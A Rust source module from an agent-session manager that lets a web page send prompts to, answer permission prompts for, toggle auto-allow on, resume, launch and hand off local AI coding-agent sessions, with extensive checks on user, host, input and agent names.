//! The four things the page can do to a session, rather than say about it.
//!
//! Typing a prompt at a live agent, resuming a dead one, handing one's work to a
//! different harness, and answering which harnesses are available to hand it to.
//! Every one of them already existed for the terminal — [`crate::inject`],
//! [`crate::rmux`], [`crate::handoff`] — and none of it is reimplemented here.
//! What this module is, is the part that has to be different because the caller
//! is a socket rather than a keypress:
//!
//! - **It refuses a remote row.** A session read over ssh names a pid and a
//!   directory on *that* machine. Typing at that pid here reaches whatever local
//!   process happens to hold the number, which is the one failure mode worth
//!   more care than the feature is worth. Run `cctop serve` on that machine.
//! - **It refuses another user's row** wherever it would reach the agent's
//!   keyboard or start one on their transcript. A `cctop serve` run as root
//!   lists every user's sessions; it types into none of them, and resumes or
//!   hands off none — see [`crate::inject::not_theirs`].
//! - **It bounds what it will send.** A prompt is [`MAX_PROMPT_CHARS`] and no
//!   control characters, because the receiving end is a terminal in raw mode and
//!   an escape sequence typed into one is not a prompt — it is a keystroke the
//!   agent's TUI will act on.
//! - **It never leaves an agent it started unreachable.** A resume or a handoff
//!   goes into a detached rmux session named the way cctop names them, so the
//!   answer can say how to get to it and the terminal UI lists it as a tab the
//!   next time it looks. Without rmux there is nowhere to put a process that
//!   outlives the request, and the action says that instead of starting an agent
//!   attached to a socket that is about to close.
//!
//! # What this is not
//!
//! It does not stop, kill or delete anything. Every action here either adds a
//! turn to a conversation or starts an agent; none of them destroys work, so the
//! worst outcome of a mistaken request is an agent doing something unwanted in a
//! directory, which is recoverable, rather than a session gone, which is not.
//! Stopping an agent stays a terminal thing, where the confirmation prompt is.

use crate::handoff;
use crate::session::{Session, SessionData};
use serde::Serialize;

/// The longest prompt that will be typed at an agent.
///
/// Long enough for a real instruction with a path and a paragraph of context,
/// and short of a paste that would be better written to a file and pointed at —
/// which is the shape [`handoff`] already uses for exactly this reason.
pub const MAX_PROMPT_CHARS: usize = 4000;

/// How long the launch of a handed-off agent is given before the brief is typed
/// at it.
///
/// Only for the harnesses that take no opening prompt on their command line.
/// See [`handoff::opening_argv`] for why an argument is the better path and what
/// goes wrong on this one — the delay is a mitigation, not a fix.
const HANDOFF_SETTLE: std::time::Duration = std::time::Duration::from_millis(1500);

/// What happened, in the shape the page renders.
#[derive(Debug, Serialize)]
pub struct Done {
    /// One sentence for the reader, whether it worked or not.
    pub message: String,
    /// The rmux session an action started or found, when there is one, so the
    /// answer can tell someone at a terminal where their agent went.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rmux: Option<String>,
}

/// Where the page can reach this session's own terminal, and how far that reach
/// goes.
#[derive(Debug, Serialize)]
pub struct Terminal {
    /// The rmux operator link, for the page to frame. A shell credential: it is
    /// never logged, never put on the status line, and never returned to a
    /// request that did not carry the token.
    pub url: String,
    /// Whether that link travels through cctop's quick tunnel. `false` means it
    /// resolves to this machine's loopback and works only in a browser already
    /// on it — which the page says rather than showing an empty frame.
    pub tunnelled: bool,
    /// The rmux session the terminal is a client of, so the page can ask
    /// `/api/window/<name>` whether its client holds the window.
    pub name: String,
}

/// Where an image the page sent was written, for the prompt to name.
#[derive(Debug, Serialize)]
pub struct Filed {
    /// The absolute path on *this* machine — the one the agent runs on, which
    /// is the whole point of the route: the image was on the reader's laptop
    /// and the agent cannot open anything there.
    pub path: String,
}

/// Every failure is a sentence and a status, because the page shows the sentence
/// and the browser needs the status.
pub type Failed = (u16, String);

/// Write an image the page pasted, and give back the path to put in a prompt.
///
/// The one way an image reaches an agent on a machine you are only sshed into.
/// A terminal carries text and nothing else, so the picture in your clipboard
/// cannot cross that way — but a browser can read a real image off the
/// clipboard, and this page is already talking to the machine the agent is on.
/// So the bytes come over the connection cctop already has, land in a file
/// here, and the agent is handed the path exactly as `F9` hands it one locally.
///
/// Reuses the terminal side's sniff rather than trusting the content type: what
/// is written is a real image or the request is refused, so nothing else can
/// be deposited on the machine through a route whose name says "image".
pub fn image(data: &str) -> Result<Filed, Failed> {
    let Some(image) = crate::clipboard::image_from_paste(data) else {
        return Err((400, "only an image can be pasted here".into()));
    };
    match crate::clipboard::write_image(&image) {
        Ok(path) => Ok(Filed {
            path: path.display().to_string(),
        }),
        Err(e) => Err((503, format!("could not write the image here: {e}"))),
    }
}

fn done(message: impl Into<String>) -> Result<Done, Failed> {
    Ok(Done {
        message: message.into(),
        rmux: None,
    })
}

/// Type `text` at the agent driving `session`, and submit it.
///
/// The prompt is refused rather than sanitised when it carries control
/// characters. Stripping them would send *something*, and the something would
/// differ from what the sender read back on their own screen — which for a
/// surface whose whole job is to be trusted with a prompt is worse than a
/// refusal that says why.
pub fn send(session: &Session, text: &str) -> Result<Done, Failed> {
    yours(session)?;
    let text = text.trim();
    if text.is_empty() {
        return Err((400, "nothing to send".into()));
    }
    if text.chars().count() > MAX_PROMPT_CHARS {
        return Err((
            413,
            format!("a prompt is at most {MAX_PROMPT_CHARS} characters"),
        ));
    }
    // A newline is the submit key on a pty, so one inside the text would send
    // the first line and leave the rest typed at whatever came next.
    if let Some(bad) = text.chars().find(|c| c.is_control()) {
        return Err((
            400,
            match bad {
                '\n' | '\r' => "a prompt is one line — it is submitted for you".into(),
                _ => "a prompt cannot contain control characters".into(),
            },
        ));
    }
    let Some(pid) = session.root_pid() else {
        return Err((
            409,
            "nothing is running this session — resume it first".into(),
        ));
    };
    match crate::inject::send_line(pid, text) {
        Ok(()) => done("Sent"),
        // The message names every way in, since which ones apply depends on how
        // the agent was started and that is not something the sender can see.
        Err(why) => Err((409, why)),
    }
}

/// Press the key that answers the prompt this session is holding.
///
/// Not a line of text — the prior version of this sent the words "yes" and
/// "no" to a permission prompt, and Claude Code reads Enter in one as picking
/// the highlighted option — which is "Yes". So "No" allowed the tool. Each
/// harness is pressed the key its own menu names, and only when the row says
/// it is asking: a `1` typed into a composer is a stray character in someone's
/// next prompt, not an answer to anything.
///
/// Deny is Esc everywhere, because it is the one key both menus bind to "no"
/// whatever else they list — the number of the "No" option moves as the menu
/// grows ("always allow", "switch to auto mode"). Allow is the first option,
/// which is "Yes" in both and the only one that never widens what is allowed.
pub fn answer(session: &Session, choice: &str) -> Result<Done, Failed> {
    use crate::inject::Key;
    yours(session)?;
    let allow = match choice {
        "allow" => true,
        "deny" => false,
        _ => return Err((400, "an answer is `allow` or `deny`".into())),
    };
    if session.activity_state != crate::session::ActivityState::Asking {
        return Err((409, "this session is not asking anything right now".into()));
    }
    // A question with choices is not a permission prompt: `1` there picks the
    // first answer and Esc throws the question away. Refused here as well as
    // never offered by the page, since a page from before this knew no better.
    if session.asking_question {
        return Err((
            409,
            "this is a question with choices, not a permission prompt — pick one of its answers"
                .into(),
        ));
    }
    // ponytail: Claude Code and Codex only, the two whose menus were driven and
    // checked. Antigravity documents `y` and `n`, but the person can rebind
    // them, and its Esc and `2` do not always mean no, so it waits for its
    // command, edit and create prompts to be driven. Gemini and OpenCode
    // report prompts too, but pressing a guessed key at a menu that means
    // something else by it is how "No" came to allow.
    let key = match (session.provider, allow) {
        (crate::pricing::Provider::Claude, true) => Key::Char('1'),
        (crate::pricing::Provider::Codex, true) => Key::Char('y'),
        (crate::pricing::Provider::Claude | crate::pricing::Provider::Codex, false) => Key::Escape,
        (other, _) => {
            return Err((
                409,
                format!(
                    "cctop does not know how {} answers a prompt — answer it in its terminal",
                    other.as_str()
                ),
            ));
        }
    };
    let Some(pid) = session.root_pid() else {
        return Err((
            409,
            "nothing is running this session — resume it first".into(),
        ));
    };
    match crate::inject::press(pid, key) {
        Ok(()) => {
            // Every other cctop watching this session hears about the answer
            // over the hook socket and stops asking — the agent's own next
            // event is a while coming, and a denied turn sends none at all.
            crate::hook::announce_answer(&session.session_id, allow);
            done(if allow { "Allowed" } else { "Denied" })
        }
        Err(why) => Err((409, why)),
    }
}

/// Switch YOLO on or off for this session: every permission prompt it raises
/// answered "allow", by [`crate::yolo`], until it is switched off, the session
/// ends, or another process takes it over.
///
/// On is held to everything [`answer`] is held to, checked now rather than at
/// the first prompt so the person is told at the switch, not left believing a
/// session is being waved through when its prompts can never be answered: a
/// local row, a harness whose menu cctop knows — or, for `agy`, whose hook is
/// installed — and an agent running to answer. Off is always allowed — it is
/// the way out, and a way out that can be refused is not one.
///
/// `from` is where the switch was thrown, for the lasting record in
/// [`crate::yolo_log`].
pub fn yolo(session: &Session, on: bool, from: crate::yolo_log::Origin) -> Result<Done, Failed> {
    if on {
        yours(session)?;
        match session.provider {
            crate::pricing::Provider::Claude | crate::pricing::Provider::Codex => {}
            // The hook is the only way in, so a switch without it is a
            // promise nothing keeps.
            crate::pricing::Provider::Antigravity => {
                // That hook knows the session by its conversation's id, which
                // a row standing for a bare process does not have.
                if session.process_only() {
                    return Err((
                        409,
                        "this agy has no conversation cctop can see yet — send it its first \
                         prompt, then switch YOLO on"
                            .into(),
                    ));
                }
                if !crate::hook::agy_yolo_installed(session.work_dir().as_deref()) {
                    return Err((
                        409,
                        "YOLO for agy needs cctop's hooks — run `cctop --install-hooks`, \
                         then restart this session"
                            .into(),
                    ));
                }
            }
            other => {
                return Err((
                    409,
                    format!(
                        "cctop does not know how {} answers a prompt, so it cannot answer them all",
                        other.as_str()
                    ),
                ));
            }
        }
    }
    // The process is what the hook matches on, beside the id: see
    // [`crate::yolo`]. A session with nothing running has no process to give
    // the permission to.
    let agent = match on {
        true => match session.root_pid() {
            Some(pid) => Some(pid),
            None => return Err((409, "nothing is running this session".into())),
        },
        false => None,
    };
    let how = crate::yolo::Switch {
        from,
        cwd: Some(session.label_source.clone()).filter(|c| !c.is_empty()),
        harness: Some(session.provider.as_str().to_string()),
    };
    match crate::yolo::set(&session.session_id, agent, &how) {
        Ok(()) => done(match on {
            true if session.provider == crate::pricing::Provider::Antigravity => {
                "YOLO on — agy asks only where your own rules say so; if it still asks for \
                 everything, restart it to load cctop's hooks"
            }
            true => "YOLO on — every prompt in this session will be allowed",
            false => "YOLO off — prompts wait for you again",
        }),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            Err((409, "the agent running this session has just exited".into()))
        }
        Err(e) => Err((503, format!("could not write the YOLO switch: {e}"))),
    }
}

/// Start this session's harness back up on this session's transcript.
///
/// The counterpart of `R` in the terminal, and the only way into a session cctop
/// did not start: there is no pty to borrow, so the agent is launched afresh and
/// handed the transcript by the harness's own resume command.
pub fn resume(session: &Session) -> Result<Done, Failed> {
    // Another user's session would be resumed as root, in their directory, on
    // their transcript — root-owned files left in a home that is not root's.
    yours(session)?;
    // Checked before the liveness guard so the refusal says the true reason:
    // a `_pid_` row is always running, and "something is already running this
    // session" would imply there is a session to run.
    if session.process_only() {
        return Err((
            409,
            "no transcript claims this process — there is nothing to resume".into(),
        ));
    }
    if session.leftover {
        return Err((409, crate::archive::LEFTOVER.into()));
    }
    // Moved to another machine and running there: a resume here would be a
    // second agent on one conversation, just further apart.
    if let Some(moved) = crate::migrate::moved_to(session.provider, &session.session_id) {
        return Err((409, crate::migrate::moved_refusal(&moved)));
    }
    if let Some(why) = session.archived_refusal() {
        return Err((409, why));
    }
    let Some(argv) = session.resume_argv() else {
        return Err((
            409,
            format!(
                "{} sessions cannot be resumed from a shell",
                session.surface.label(session.provider)
            ),
        ));
    };
    if !crate::shim::is_command(&argv[0]) {
        return Err((409, format!("{} is not installed on this machine", argv[0])));
    }
    // Resumed under the account the transcript lives in. For Codex this is the
    // difference between resuming and not: a session id under `~/.codex-work`
    // does not exist under `~/.codex`, so the resume would open a blank session
    // and report nothing wrong.
    let argv = under_profile(session, argv);

    // Named after the session, so resuming it twice reattaches to the agent
    // already doing it rather than starting a rival on one transcript — which no
    // harness coordinates, and which is why the terminal asks before doing it.
    let name = crate::rmux::name_for_session(session.provider.as_str(), &session.session_id);
    if crate::rmux::exists(&name) {
        return Ok(Done {
            message: format!("Already running — attach with `cctop mux attach {name}`"),
            rmux: Some(name),
        });
    }
    if session.is_running() {
        return Err((
            409,
            "something is already running this session — two agents on one \
             transcript is not something the harnesses coordinate"
                .into(),
        ));
    }
    let warning = crate::archive::restore_for_resume(session).map_err(|why| (409, why))?;
    launch(&argv, &name, session.work_dir().as_deref())?;
    let warning = warning.map(|w| format!(" ({w})")).unwrap_or_default();
    Ok(Done {
        message: format!("Resumed — attach with `cctop mux attach {name}`{warning}"),
        rmux: Some(name),
    })
}

/// Start `agent` fresh, in `cwd` — the browser's `n`.
///
/// The agent has to be one cctop knows, for the same reason `handoff` says: a
/// string that reaches `Command::new` from a socket is a remote shell with
/// extra steps. The directory is the one free choice the request gets, and it
/// has to name a directory that exists — anywhere else the agent would launch
/// into, the terminal's launcher already knows about.
pub fn launch_agent(agent: &str, cwd: Option<&str>) -> Result<Done, Failed> {
    launch_new(agent, cwd, &crate::launch_opts::Options::default(), None)
}

/// [`launch_agent`], with a model, a permission setting and an account — what
/// a sibling's launcher asks for when it starts an agent here (`cctop mux
/// new`).
///
/// The settings arrive as words and become flags only here, through
/// [`launch_opts`](crate::launch_opts), which refuses any this agent does not
/// take: the argv is this machine's to build, never the asker's. The account
/// is one of this machine's own profiles, already looked up by name, and goes
/// in front the way the terminal's launcher puts one
/// ([`argv_under_profile`](crate::config::argv_under_profile)).
pub fn launch_new(
    agent: &str,
    cwd: Option<&str>,
    options: &crate::launch_opts::Options,
    profile: Option<&crate::config::Profile>,
) -> Result<Done, Failed> {
    launch_under(agent, cwd, options, profile, None)
}

/// [`launch_new`], with the account still a name and in a new worktree of the
/// directory's repository — the web launcher's options, which are the
/// terminal launcher's.
///
/// The agent, the directory, the flags and the account are checked before the
/// worktree is made, so a refused setting leaves no branch behind for a
/// launch that never happened; the branch name is git's to check as it makes
/// it.
///
/// The account is one [`launchable_named`](crate::config::launchable_named)
/// lists for the agent: a name, never a directory or a token from the request.
///
// ponytail: a launch that fails after the worktree is made (rmux missing, a
// name taken) leaves the checkout and its branch in place — removing a branch
// git may have checked out, not created, is not this function's call.
pub fn launch_here(
    agent: &str,
    cwd: Option<&str>,
    options: &crate::launch_opts::Options,
    account: Option<&str>,
    branch: Option<&str>,
) -> Result<Done, Failed> {
    launch_under(agent, cwd, options, account_named(agent, account)?, branch)
}

/// What [`launch_new`] and [`launch_here`] share, once the account is a
/// profile: a sibling's request names it and has it looked up before it gets
/// here, the web launcher's is looked up by [`launch_here`].
fn launch_under(
    agent: &str,
    cwd: Option<&str>,
    options: &crate::launch_opts::Options,
    profile: Option<&crate::config::Profile>,
    branch: Option<&str>,
) -> Result<Done, Failed> {
    if !agents().iter().any(|known| known == agent) {
        return Err((
            400,
            format!("{agent} is not an agent cctop found on this machine"),
        ));
    }
    let dir = match cwd.map(str::trim).filter(|c| !c.is_empty()) {
        Some(cwd) => {
            let path = std::path::PathBuf::from(crate::util::untildify(cwd));
            match path.is_dir() {
                true => Some(path),
                false => {
                    return Err((400, format!("{cwd} is not a directory on this machine")));
                }
            }
        }
        // Home rather than wherever `cctop serve` was started: a new agent with
        // no stated directory belongs where the user's files are, not where
        // this server happened to be launched.
        None => Some(crate::config::HOME.clone()),
    };
    let flags = options.flags(agent).map_err(|why| (400, why))?;
    let argv: Vec<String> = std::iter::once(agent.to_string()).chain(flags).collect();
    let argv = match profile {
        Some(profile) => crate::config::argv_under_profile(argv, profile),
        None => argv,
    };
    let dir = match branch.map(str::trim).filter(|b| !b.is_empty()) {
        Some(branch) => {
            let from = dir.unwrap_or_else(|| crate::config::HOME.clone());
            let (base, repo) =
                crate::worktree::fork_point(&from).map_err(|why| (400, why.to_string()))?;
            let made = crate::worktree::add_worktree(&base, &repo, branch)
                .map_err(|why| (400, format!("worktree: {why}")))?;
            Some(made)
        }
        None => dir,
    };
    let name = crate::rmux::free_name(agent);
    launch(&argv, &name, dir.as_deref())?;
    Ok(Done {
        message: format!("Started {agent} — attach with `cctop mux attach {name}`"),
        rmux: Some(name),
    })
}

/// The launchable account `account` names for `agent`, `None` for none named.
pub fn account_named(
    agent: &str,
    account: Option<&str>,
) -> Result<Option<&'static crate::config::Profile>, Failed> {
    let Some(name) = account.map(str::trim).filter(|a| !a.is_empty()) else {
        return Ok(None);
    };
    crate::pricing::Provider::parse(agent)
        .and_then(|provider| crate::config::launchable_named(provider, name))
        .map(Some)
        .ok_or_else(|| (400, format!("no account {name} for {agent} here")))
}

/// Start `agent` fresh in `path` on the ssh host `host` — the browser's
/// launcher given `host:path`.
///
/// The same gates as [`launch_agent`] for the agent, and one more: it has to
/// have a way to run its commands on the host ([`sandbox::reach`]), since the
/// alternative is an agent that edits files over there and runs its tests
/// over here. The host has to be one ssh would read as a host
/// ([`remote_launch::host_ok`]), not an option.
///
/// Nothing is asked of the host here, and nothing waits on it: the sandbox
/// connects inside the rmux session, where a host that wants a password or a
/// host-key answer has a terminal to ask on — the session page's — and where
/// a failure stays on screen. `problem` is the caller's check of the
/// directory, asked only once the request is otherwise good — it may connect
/// to the host — and a reason from it refuses the launch.
///
/// [`sandbox::reach`]: crate::sandbox::reach
/// [`remote_launch::host_ok`]: crate::remote_launch::host_ok
pub fn launch_remote(
    agent: &str,
    host: &str,
    path: &str,
    options: &crate::launch_opts::Options,
    account: Option<&str>,
    problem: impl FnOnce() -> Option<String>,
) -> Result<Done, Failed> {
    if !agents().iter().any(|known| known == agent) {
        return Err((
            400,
            format!("{agent} is not an agent cctop found on this machine"),
        ));
    }
    if crate::sandbox::reach(agent) == crate::sandbox::Reach::Local {
        return Err((400, crate::sandbox::local_only(agent)));
    }
    if !crate::remote_launch::host_ok(host) {
        return Err((400, format!("{host} is not an ssh host name")));
    }
    let flags = options.flags(agent).map_err(|why| (400, why))?;
    let profile = account_named(agent, account)?;
    if let Some(why) = problem() {
        return Err((400, why));
    }
    let exe = crate::mux::own_exe();
    // The flags after the location, as the agent arguments `cctop sandbox`
    // hands on, and the account as the environment the sandbox inherits —
    // how the terminal's launcher carries both to an ssh host.
    let mut argv = crate::remote_launch::sandbox_argv(&exe, agent, host, path);
    argv.extend(flags);
    let argv = match profile {
        Some(profile) => crate::config::argv_under_profile(argv, profile),
        None => argv,
    };
    let name = crate::rmux::free_name(&format!("{agent}-{host}"));
    launch(&argv, &name, Some(crate::config::HOME.as_path()))?;
    Ok(Done {
        message: format!("Started {agent} on {host} — attach with `cctop mux attach {name}`"),
        rmux: Some(name),
    })
}

/// `argv` run under the account whose directory this session was read out of.
///
/// Resumed under the account the transcript lives in. For Codex this is the
/// difference between resuming and not: a session id under `~/.codex-work` does
/// not exist under `~/.codex`, so the resume would open a blank session and
/// report nothing wrong.
fn under_profile(session: &Session, argv: Vec<String>) -> Vec<String> {
    match profile_of(session) {
        Some(profile) => crate::config::argv_under_profile(argv, profile),
        None => argv,
    }
}

/// The profile a session was read out of, when it still exists.
fn profile_of(session: &Session) -> Option<&'static crate::config::Profile> {
    let name = session.profile.as_deref()?;
    crate::config::profile_named(session.provider, name)
}

/// Write `session`'s brief and start `target` on it, in the same directory.
///
/// This is the cross-harness move: a resume puts the same harness back on the
/// same transcript, and a handoff carries what the session was doing across to
/// a different agent entirely — the one thing no harness can do for itself,
/// since each can only read its own transcripts. Or to the same harness under
/// another account, which is the move to make when one subscription has run
/// out of window and another has not.
///
/// The (agent, account) pair has to be one [`handoff::targets`] offers for this
/// session, not merely one that parses. That is the same list the page drew
/// its menu from, so it is what keeps an account name away from a directory it
/// does not name, and the session from being handed to the account it is
/// already on.
pub fn handoff(
    session: &Session,
    data: Option<&SessionData>,
    agent: &str,
    account: Option<&str>,
) -> Result<Done, Failed> {
    // As for `resume`: the new agent would run as root in their directory.
    yours(session)?;
    // The agent has to be one cctop knows, not a command from the request. A
    // string that reaches `Command::new` from a socket is a remote shell with
    // extra steps, however well the token in front of it is kept.
    if !agents().iter().any(|known| known == agent) {
        return Err((
            400,
            format!("{agent} is not an agent cctop found on this machine"),
        ));
    }
    let wanted = handoff::Target {
        agent: agent.to_string(),
        account: account
            .map(str::trim)
            .filter(|a| !a.is_empty())
            .map(str::to_string),
    };
    let Some(target) = handoff::targets(session).into_iter().find(|t| *t == wanted) else {
        return Err((
            400,
            format!(
                "{} is not somewhere this session can be handed — it is the \
                 account the session is already on, or one cctop does not know",
                wanted.label()
            ),
        ));
    };
    // Claude to Claude there is a better handoff than a summary: the receiving
    // agent reads the same transcript format the sending one wrote, so it can be
    // resumed onto a copy of the conversation itself. `handoff::fork` says what
    // that costs and why it is still the right trade.
    if target.agent == "claude"
        && let Some(transcript) = handoff::forkable(session)
    {
        return forked(session, transcript, &target);
    }
    // Codex to Codex is only ever a change of account — the session's own pair
    // is never offered — and the receiving login reads the rollout as written.
    if let Some(copied) = codex_forked(session, &target) {
        match copied {
            Ok(done) => return Ok(done),
            Err(reason) => crate::elog::event(
                "handoff",
                "codex-fork-fallback",
                serde_json::json!({ "account": target.account, "reason": reason }),
            ),
        }
    }
    // Between two harnesses that keep a file of JSON lines, the same trade is
    // available by transcode rather than by copy: `crate::convert` reads one
    // store and writes the other, and the receiving agent resumes onto that.
    // Only reached when the copy above did not apply, so a Claude session going
    // to Claude still keeps every record the copy carries over byte for byte.
    if let Some(converted) = converted(session, &target) {
        return match converted {
            Ok(converted) => Ok(converted),
            // A conversion that could not be written is not a failure of the
            // handoff: the brief below is a working handoff with less of the
            // conversation in it, which is the trade `handoff` exists for.
            Err(reason) => {
                crate::elog::event(
                    "handoff",
                    "convert-fallback",
                    serde_json::json!({ "agent": target.agent, "reason": reason }),
                );
                brief_handoff(session, data, &target)
            }
        };
    }
    brief_handoff(session, data, &target)
}

/// Hand a session over as a brief: a markdown summary the receiving agent is
/// pointed at, rather than the conversation itself.
///
/// The shape every handoff falls back to, and the only one available to a
/// harness whose store cctop cannot write — or to a pair that
/// [`crate::convert`] does not yet transcode between.
fn brief_handoff(
    session: &Session,
    data: Option<&SessionData>,
    target: &handoff::Target,
) -> Result<Done, Failed> {
    let brief = handoff::build(session, data);
    let path = handoff::write(&brief)
        .map_err(|e| (503, format!("could not write the handoff brief: {e}")))?;
    let line = handoff::prompt_for(&path);

    let agent = target.agent.as_str();
    let argv = target.argv(vec![agent.to_string()]);
    // Handed over in the argv wherever the harness takes an opening prompt.
    // `handoff::opening_argv` documents why that is not the same as typing it:
    // an agent still asking the terminal what it can do eats part of whatever
    // is in the input queue, and a half-swallowed path looks like a whole one.
    let opening = handoff::opening_argv(&argv, &line);
    let name = crate::rmux::free_name(agent);
    launch(
        opening.as_ref().unwrap_or(&argv),
        &name,
        session.work_dir().as_deref(),
    )?;
    record_account(&name, target);

    if opening.is_none() {
        // Nowhere to put the brief but the keyboard, and not until the agent is
        // reading one. The thread outlives the request on purpose: the answer
        // should not wait a second and a half to say the agent started.
        let name_for_thread = name.clone();
        std::thread::spawn(move || {
            std::thread::sleep(HANDOFF_SETTLE);
            if let Some(pid) = crate::rmux::agent_pid(&name_for_thread) {
                let _ = crate::inject::send_line(pid, &line);
            }
        });
    }
    Ok(Done {
        message: format!(
            "Handed {} to {} — attach with `cctop mux attach {name}`",
            brief.summary(),
            target.label()
        ),
        rmux: Some(name),
    })
}

/// Write down which account the agent in `name` runs under, so the terminal
/// UI's tab for it says so.
///
/// The default account writes nothing, which is what an unset option already
/// means — see [`crate::rmux::set_profile`].
fn record_account(name: &str, target: &handoff::Target) {
    if let Some(account) = target.account.as_deref().filter(|a| *a != "default") {
        crate::rmux::set_profile(name, account);
    }
}

/// The transcode of this session into `target`'s store, if cctop can do one.
///
/// `None` for a pair that cannot be converted, and for a session with no
/// transcript on this disk to read — either way the caller has a brief to fall
/// back on, so the distinction matters only in what gets written.
fn converted(session: &Session, target: &handoff::Target) -> Option<Result<Done, String>> {
    if !crate::convert::convertible_session(session) {
        return None;
    }
    let provider = crate::pricing::Provider::parse(&target.agent)?;
    if !crate::convert::convertible(session.provider, provider) {
        return None;
    }
    let transcript = session.data_file.as_deref()?;
    // The receiving account's store, not the sending one's: handing a personal
    // session to a work login has to write it where that login will look.
    let home = home_of(target)?;
    Some(
        crate::convert::convert(session.provider, transcript, provider, &home)
            .ok_or_else(|| "the transcript could not be read or written in that format".to_string())
            .and_then(|written| resume_converted(session, &written, target)),
    )
}

/// The store `target` keeps its sessions in: its account's directory, or the
/// harness's conventional one when it names none.
///
/// A converted or copied session is written for whoever resumes it, so it goes
/// where the receiving account looks. A token account names the conventional
/// directory, which is where its history lives anyway. Writing into `~/.claude`
/// and launching a work login would leave the copy where the work login never
/// looks, which is the mistake [`crate::handoff::fork`] avoids by taking the
/// directory explicitly.
fn home_of(target: &handoff::Target) -> Option<std::path::PathBuf> {
    if let Some(profile) = target.profile() {
        return Some(profile.dir.clone());
    }
    Some(match crate::pricing::Provider::parse(&target.agent)? {
        crate::pricing::Provider::Claude => crate::config::CLAUDE_CONFIG_DIR.clone(),
        crate::pricing::Provider::Codex => crate::config::CODEX_HOME.clone(),
        _ => return None,
    })
}

/// Start the receiving agent resumed onto the converted transcript.
///
/// The harness and the id both come off the [`crate::convert::Converted`]
/// rather than off the request, so the agent that is started and the store the
/// conversation was written into cannot disagree — which would resume a
/// session that does not exist and report a handoff that did not happen.
fn resume_converted(
    session: &Session,
    converted: &crate::convert::Converted,
    target: &handoff::Target,
) -> Result<Done, String> {
    let provider = converted.provider;
    let agent = provider.as_str();
    let argv = match provider {
        crate::pricing::Provider::Claude => vec![
            "claude".to_string(),
            "--resume".to_string(),
            converted.session_id.clone(),
        ],
        crate::pricing::Provider::Codex => vec![
            "codex".to_string(),
            "resume".to_string(),
            converted.session_id.clone(),
        ],
        _ => return Err("that harness has no resume command cctop knows".into()),
    };
    let argv = target.argv(argv);
    let name = crate::rmux::free_name(agent);
    // Launched from the session's own directory, which is what the converted
    // transcript recorded as its `cwd` — and both harnesses filter their resume
    // pickers on it, so launching elsewhere would start an agent that cannot
    // see the conversation it was just handed.
    let cwd = session.work_dir();
    launch(&argv, &name, cwd.as_deref()).map_err(|(_, why)| why)?;
    record_account(&name, target);
    // The id is named because it usually *is* the source session's, and a user
    // comparing the two stores will want to know whether it was kept. When it
    // was not, the marker written into the transcript still says which session
    // this is a copy of — that is the whole point of writing one.
    let note = match converted.id_kept {
        true => "under its own id".to_string(),
        false => format!(
            "as {}, the id it was converted from being taken",
            converted.session_id
        ),
    };
    crate::elog::event(
        "handoff",
        "converted",
        serde_json::json!({
            "agent": agent,
            "session": converted.session_id,
            "id_kept": converted.id_kept,
            "transcript": converted.path.to_string_lossy(),
        }),
    );
    Ok(Done {
        message: format!(
            "Handed the conversation to a new {} {note} — attach with `cctop mux attach {name}`",
            target.label()
        ),
        rmux: Some(name),
    })
}

/// Copy this session's transcript and start a second Claude on the copy.
///
/// The two agents share everything said so far and nothing after it: the copy
/// is what keeps this a handoff rather than two agents appending to one
/// transcript, which is the thing [`resume`] refuses to do. The copy goes into
/// the receiving account's directory and the agent is started under it, so a
/// session moved off an exhausted login spends the other one.
fn forked(
    session: &Session,
    transcript: &std::path::Path,
    target: &handoff::Target,
) -> Result<Done, Failed> {
    let config_dir = home_of(target).unwrap_or_else(|| crate::config::CLAUDE_CONFIG_DIR.clone());
    let id = handoff::fork(transcript, &config_dir)
        .map_err(|e| (503, format!("could not copy the transcript: {e}")))?;
    let argv = target.argv(vec!["claude".into(), "--resume".into(), id]);
    // A fresh id, so unlike a resume there is nothing to be idempotent about:
    // the copy has never been opened by anything.
    let name = crate::rmux::free_name("claude");
    launch(&argv, &name, session.work_dir().as_deref())?;
    record_account(&name, target);
    Ok(Done {
        message: format!(
            "Handed the conversation to a new {} — attach with `cctop mux attach {name}`",
            target.label()
        ),
        rmux: Some(name),
    })
}

/// Copy this Codex session's rollout into another Codex account and resume it
/// there, when that is what `target` is.
///
/// `None` when it is not — another harness, or a session with no rollout on
/// this disk. An `Err` is a copy that failed, which the caller answers with a
/// brief rather than with a failure.
fn codex_forked(session: &Session, target: &handoff::Target) -> Option<Result<Done, String>> {
    if target.agent != "codex"
        || session.provider != crate::pricing::Provider::Codex
        || !crate::convert::convertible_session(session)
    {
        return None;
    }
    let rollout = session.data_file.as_deref()?;
    let home = home_of(target)?;
    let id = match handoff::fork_codex(rollout, &home) {
        Ok(id) => id,
        Err(e) => return Some(Err(e.to_string())),
    };
    let argv = target.argv(vec!["codex".into(), "resume".into(), id]);
    let name = crate::rmux::free_name("codex");
    if let Err((_, why)) = launch(&argv, &name, session.work_dir().as_deref()) {
        return Some(Err(why));
    }
    record_account(&name, target);
    Some(Ok(Done {
        message: format!(
            "Handed the conversation to a new {} — attach with `cctop mux attach {name}`",
            target.label()
        ),
        rmux: Some(name),
    }))
}

/// The agents on this machine a session can be handed to — see
/// [`handoff::agents`], which the launcher's handoff asks too.
pub fn agents() -> Vec<String> {
    handoff::agents()
}

/// Put `argv` in a detached session of cctop's daemon called `name`.
///
/// A session rather than a bare child process, for a reason that is not
/// stylistic: a connection thread's children die with the request, and an
/// agent needs a terminal to run in and to still be there afterwards. The
/// daemon provides both and is how cctop hosts every agent it keeps alive, so
/// an agent started from the browser is one the terminal UI lists and can
/// attach to.
fn launch(argv: &[String], name: &str, cwd: Option<&std::path::Path>) -> Result<(), Failed> {
    crate::rmux::start_detached(argv, name, cwd)
        .map_err(|why| (503, format!("could not start {}: {why}", argv[0])))
}

/// Refuse a row that came from another machine.
///
/// Every action below signals a pid, opens a directory or writes a file, and all
/// three are about *this* filesystem. See [`crate::session::Remote`].
pub fn local(session: &Session) -> Result<(), Failed> {
    match &session.remote {
        Some(remote) => Err((
            409,
            format!(
                "this session is on {} — run cctop serve there to act on it",
                remote.host
            ),
        )),
        None => Ok(()),
    }
}

/// [`local`], and not another user's: every action that reaches an agent's
/// keyboard — a line, a key, YOLO's standing answer, a terminal link — asks
/// this, and so does every one that starts an agent on their transcript, a
/// resume or a handoff. Root is shown every user's sessions, and its keys would reach theirs
/// as their own; see [`crate::inject::not_theirs`].
